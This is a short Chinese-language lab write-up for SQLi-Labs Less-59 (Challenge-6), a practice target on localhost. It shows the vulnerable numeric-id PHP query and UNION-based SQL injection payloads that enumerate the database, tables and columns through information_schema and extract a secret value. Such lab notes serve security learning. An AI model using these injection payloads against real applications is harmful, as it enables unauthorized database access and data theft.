# SQLi-Labs Less-59 Challenge-6 通关笔记

> Challenge-6 = **数字型** + 数组下标输出。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-59 (Challenge-6) |
| 地址 | `http://localhost/sqli-labs/Less-59/` |
| 闭合 | **无（数字型）** |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM security.users WHERE id=$id LIMIT 0,1";
```

**没有任何引号包裹。**

---

## 三、payload

```
# 确认
?id=-1 union select 0,2,3 -- 
# → Login name : Dumb

# 库名
?id=-1 union select 0,database(),3 -- 

# 表名
?id=-1 union select 0,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 

# 列名
?id=-1 union select 0,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 

# secret
?id=-1 union select 0,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- **一个引号都不能加**
- 第一列给 0（数组下标）
- 数字型不需要 `'`

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | 无 |
| 技巧 | `union select 0,...` |
